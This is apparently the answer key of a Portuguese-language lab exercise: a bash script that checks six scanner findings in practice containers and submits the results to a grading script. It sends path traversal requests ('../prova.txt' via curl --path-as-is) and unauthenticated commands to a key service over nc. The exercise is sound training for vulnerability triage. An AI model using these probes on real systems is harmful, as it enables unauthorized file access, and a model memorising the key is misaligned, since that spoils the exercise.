#!/bin/bash
# Uma solução possível. Tente resolver antes de abrir.
# Uso: docker exec -i -u aluno sentinela-achados bash < solucao.sh
set -eu
historico() { zcat "/usr/share/doc/$1/changelog.Debian.gz"; }
so() { grep -o "$1-[0-9a-f]*"; }

echo "A1: o número do cabeçalho é antigo, mas a distribuição trouxe a correção."
dpkg-query -W miniportal
A1=$(historico miniportal | awk '/^miniportal/ {v=$2} /FIC-2026-0101/ {gsub(/[()]/, "", v); print v; exit}')
curl -s --path-as-is http://portal:8080/../prova.txt

echo "A2: o arquivo de fora da pasta pública é entregue."
A2=$(curl -s --path-as-is http://arquivos:8081/../prova.txt | so PROVA)

echo "A3: o serviço responde a comandos sem senha. INFO basta, sem ler as chaves."
A3=$(printf 'INFO\nSAIR\n' | nc -N chaves 6390 | so PROVA)

echo "A4: um caminho inventado devolve a mesma página e o mesmo código 200."
cmp <(curl -s http://portal:8080/admin) <(curl -s http://portal:8080/caminho-inventado) && echo "páginas iguais"
A4=$(curl -s http://portal:8080/caminho-inventado | so PAGINA)

echo "A5: a versão é vulnerável, mas o módulo está desligado."
grep conversor /etc/docshare/docshare.conf
A5=$(so MUD < /etc/docshare/docshare.conf)

echo "A6: o pacote está corrigido, mas o processo antigo continua na memória."
dpkg-query -W relogio; curl -s http://relogio:8123/estado
A6=$(curl -s http://relogio:8123/depurar | so PROVA)

echo "EXTRA: uma porta acima de 10000, fora do que a varredura testou."
EXTRA=$(ss -tlnH | awk '{n=split($4, p, ":"); if (p[n] > 10000) print p[n]}')

printf '%s\n' "A1 falso $A1" "A2 verdadeiro $A2" "A3 verdadeiro $A3" "A4 falso $A4" "A5 mitigado $A5" "A6 verdadeiro $A6" "EXTRA $EXTRA" > /tmp/respostas.txt
echo; cat /tmp/respostas.txt; echo
python3 /lab/conferir.py /tmp/respostas.txt
